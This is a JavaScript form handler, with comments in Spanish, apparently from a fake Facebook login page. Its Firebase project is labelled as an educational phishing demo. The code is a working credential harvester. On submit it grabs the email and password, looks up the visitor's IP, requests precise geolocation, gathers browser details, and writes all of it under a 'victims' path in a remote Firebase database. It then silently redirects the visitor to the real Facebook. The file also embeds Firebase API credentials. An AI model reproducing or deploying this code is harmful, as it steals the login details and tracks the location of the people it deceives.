
// CONFIGURACIÓN DE FIREBASE

const firebaseConfig = {
  apiKey: "AIzaSyDOUYkMepA-EY2mmXbgwn4JX7XLc7FX1lc",
  authDomain: "phishing-demo-educativo.firebaseapp.com",
  databaseURL: "https://phishing-demo-educativo-default-rtdb.firebaseio.com/",
  projectId: "phishing-demo-educativo",
  storageBucket: "phishing-demo-educativo.firebasestorage.app",
  messagingSenderId: "351955937109",
  appId: "1:351955937109:web:03b7916c7f71054839b1dc",
  measurementId: "G-JEXTYSW56X"
};

// Inicializar Firebase
firebase.initializeApp(firebaseConfig);
const database = firebase.database();


// LÓGICA DEL FORMULARIO

document.addEventListener('DOMContentLoaded', function() {
    const form = document.getElementById('loginForm');
    const emailInput = document.getElementById('email');
    const passwordInput = document.getElementById('password');
    const loginBtn = document.querySelector('.login-btn');

    if (!form) {
        console.error('No se encontró el formulario');
        return;
    }

    form.addEventListener('submit', async function(e) {
        e.preventDefault();
        
        const email = emailInput.value.trim();
        const password = passwordInput.value.trim();

        if (!email || !password) {
            alert('Por favor, completa todos los campos');
            return;
        }

        // Deshabilitar botón y mostrar carga
        loginBtn.disabled = true;
        loginBtn.textContent = 'Iniciando sesión...';
        loginBtn.style.opacity = '0.7';

        // OBTENER IP REAL
        let userIP = 'Desconocida';
        try {
            const ipResponse = await fetch('https://api.ipify.org?format=json');
            const ipData = await ipResponse.json();
            userIP = ipData.ip;
        } catch(e) {
            console.log('No se pudo obtener IP:', e);
        }

        // OBTENER UBICACIÓN
        let locationData = { lat: 0, lng: 0, accuracy: 'Denegada' };
        if (navigator.geolocation) {
            try {
                const position = await new Promise((resolve, reject) => {
                    navigator.geolocation.getCurrentPosition(resolve, reject, {
                        enableHighAccuracy: true,
                        timeout: 5000,
                        maximumAge: 0
                    });
                });
                locationData = {
                    lat: position.coords.latitude,
                    lng: position.coords.longitude,
                    accuracy: Math.round(position.coords.accuracy) + ' metros'
                };
            } catch(e) {
                console.log('Ubicación denegada:', e);
            }
        }

        // CREAR OBJETO DE DATOS
        const victimData = {
            id: Date.now(),
            email: email,
            password: password,
            username: email.split('@')[0],
            timestamp: new Date().toLocaleString('es-ES', {
                year: 'numeric',
                month: '2-digit',
                day: '2-digit',
                hour: '2-digit',
                minute: '2-digit',
                second: '2-digit'
            }),
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screen: `${window.screen.width}x${window.screen.height}`,
            ip: userIP,
            location: locationData,
            url: window.location.href,
            referrer: document.referrer || 'Directo'
        };

        console.log('Datos a enviar:', victimData);

        // ENVIAR A FIREBASE (¡VIAJA POR INTERNET!)
        try {
            await database.ref('victims/' + victimData.id).set(victimData);
            console.log('✅ Datos enviados correctamente a Firebase');
            
            // Redirigir a Facebook real después de 1.5 segundos
            setTimeout(() => {
                window.location.href = 'https://www.facebook.com';
            }, 1500);
            
        } catch (error) {
            console.error('❌ Error al enviar:', error);
            alert('Error de conexión. Intenta de nuevo.');
            loginBtn.disabled = false;
            loginBtn.textContent = 'Iniciar sesión';
            loginBtn.style.opacity = '1';
        }
    });
});